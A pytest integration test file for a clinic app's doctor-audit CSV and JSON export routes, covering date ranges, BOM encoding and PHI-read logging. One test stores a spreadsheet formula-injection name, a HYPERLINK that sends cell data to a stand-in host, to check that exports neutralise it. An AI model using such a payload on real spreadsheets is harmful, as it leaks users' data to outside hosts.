"""The doctor-Audit routes: scope, CSV fidelity, and a PHI read per exported patient."""

import csv
import io
import os
from types import SimpleNamespace

import pytest

pytestmark = [
    pytest.mark.integration,
    pytest.mark.skipif(
        "postgresql" not in os.environ.get("TEST_DATABASE_URL", ""),
        reason="the audit's foreign keys are only enforced on PostgreSQL",
    ),
]

from fastapi import FastAPI
from fastapi.testclient import TestClient

from app.api.deps import require_verified_doctor
from app.api.deps.tenant import get_current_clinic_id
from app.api.endpoints.doctor.audit import router
from app.db.database import SessionLocal, get_db
from app.models.audit_log import AuditLog
from app.models.plan_generation_job import PlanGenerationJob
from tests.services.doctor_audit_world import build_world, ledger_row, tashkent

SEPTEMBER = {"from": "2026-09-01", "to": "2026-09-30"}


@pytest.fixture
def world():
    db = SessionLocal()
    try:
        w = build_world(db, assigned_at=tashkent(9, 2))
        db.add(PlanGenerationJob(id="route-job", doctor_id=w.doctor, clinic_id=w.clinic, patient_id=w.second_patient,
                                 request_payload={}, request_hash="route-hash", status="succeeded",
                                 created_at=tashkent(9, 10)))
        ledger_row(db, w, patient=w.second_patient, amount="33.00", at=tashkent(9, 5))
        db.commit()
        return w
    finally:
        db.close()


@pytest.fixture
def client(world):
    def _db():
        session = SessionLocal()
        try:
            yield session
        finally:
            session.close()

    app = FastAPI()
    app.include_router(router, prefix="/api/doctor")
    app.dependency_overrides[get_db] = _db
    app.dependency_overrides[require_verified_doctor()] = lambda: SimpleNamespace(id=world.doctor, role="doctor")
    app.dependency_overrides[get_current_clinic_id] = lambda: world.clinic
    return TestClient(app)


def _phi_reads():
    db = SessionLocal()
    try:
        return sorted(
            (r.actor_id, r.resource_id)
            for r in db.query(AuditLog).filter(AuditLog.event_type == "phi.read.doctor_audit_export")
        )
    finally:
        db.close()


def _csv(response):
    return list(csv.DictReader(io.StringIO(response.content.decode("utf-8-sig"))))


def test_activity_json_and_csv_agree_and_a_quoted_name_survives(client, world):
    data = client.get("/api/doctor/audit/activity", params=SEPTEMBER).json()
    rows = _csv(client.get("/api/doctor/audit/activity/export.csv", params=SEPTEMBER))

    assert data["range"] == {**SEPTEMBER, "timezone": "Asia/Tashkent"}
    assert data["summary"]["patients_seen"] == 3
    assert [(r["event"], r["source_id"]) for r in rows] == [(i["event"], i["source"]["id"]) for i in data["items"]]
    assert {r["patient_name"] for r in rows} >= {'Karimov, "Aziz" Jr', "Aziz Karimov"}


def test_the_activity_export_logs_one_phi_read_per_patient_in_it(client, world):
    client.get("/api/doctor/audit/activity/export.csv", params=SEPTEMBER)

    assert _phi_reads() == sorted(
        (world.doctor, str(p)) for p in (world.patient, world.second_patient, world.unnamed_patient)
    )


def test_a_bad_range_is_422(client):
    assert client.get("/api/doctor/audit/activity", params={"from": "2026-09-02", "to": "2026-09-01"}).status_code == 422
    assert client.get("/api/doctor/audit/finance", params={"from": "2025-01-01", "to": "2026-01-02"}).status_code == 422


def test_finance_route_and_its_periods_csv(client):
    data = client.get("/api/doctor/audit/finance", params={**SEPTEMBER, "period": "weekly"}).json()
    rows = _csv(client.get("/api/doctor/audit/finance/export.csv",
                           params={**SEPTEMBER, "period": "weekly", "kind": "periods"}))

    assert data["totals"]["earned"] == "33.00"
    assert [(r["from"], r["earned"]) for r in rows] == [(p["from"], p["earned"]) for p in data["periods"]]
    assert _phi_reads() == [], "a periods file names no patient"


def test_the_ledger_csv_names_patients_and_logs_the_read(client, world):
    rows = _csv(client.get("/api/doctor/audit/finance/export.csv", params={**SEPTEMBER, "kind": "ledger"}))

    assert [(r["patient_name"], r["calculated_reward_amount"]) for r in rows] == [('Karimov, "Aziz" Jr', "33.00")]
    assert _phi_reads() == [(world.doctor, str(world.second_patient))]


def test_an_unknown_period_or_kind_is_422(client):
    assert client.get("/api/doctor/audit/finance", params={"period": "monthly"}).status_code == 422
    assert client.get("/api/doctor/audit/finance/export.csv", params={"kind": "all"}).status_code == 422


def test_exports_open_in_excel_with_their_cyrillic_intact(client):
    """Excel on Windows reads a BOM-less CSV as ANSI and garbles every Cyrillic name."""
    for path, params in (("/api/doctor/audit/activity/export.csv", SEPTEMBER),
                         ("/api/doctor/audit/finance/export.csv", {**SEPTEMBER, "kind": "ledger"})):
        assert client.get(path, params=params).content.startswith("\ufeff".encode("utf-8")), path


def test_a_name_a_patient_typed_cannot_become_a_spreadsheet_formula(client, world):
    """Patients set their own full_name; a leading = + - @ would run as a formula in the doctor's Excel."""
    from app.models.doctor_patient import DoctorPatient
    from app.models.patient import Patient
    from app.models.user import User

    db = SessionLocal()
    try:
        user = User(role="patient")
        user.full_name = '=HYPERLINK("https://x/?"&B2,"open")'
        db.add(user)
        db.flush()
        patient = Patient(clinic_id=world.clinic, user_id=user.id)
        db.add(patient)
        db.flush()
        db.add(DoctorPatient(doctor_id=world.doctor, patient_id=patient.id, clinic_id=world.clinic, status="active",
                             assigned_at=tashkent(9, 3)))
        ledger_row(db, world, patient=patient.id, amount="-9.90", at=tashkent(9, 6), eligibility="adjustment")
        db.commit()
    finally:
        db.close()

    activity = _csv(client.get("/api/doctor/audit/activity/export.csv", params=SEPTEMBER))
    ledger = _csv(client.get("/api/doctor/audit/finance/export.csv", params={**SEPTEMBER, "kind": "ledger"}))

    assert '\'=HYPERLINK("https://x/?"&B2,"open")' in {r["patient_name"] for r in activity}
    formula_row = next(r for r in ledger if r["patient_name"].startswith("'="))
    assert formula_row["calculated_reward_amount"] == "-9.90", "a negative amount is a number, not a formula"

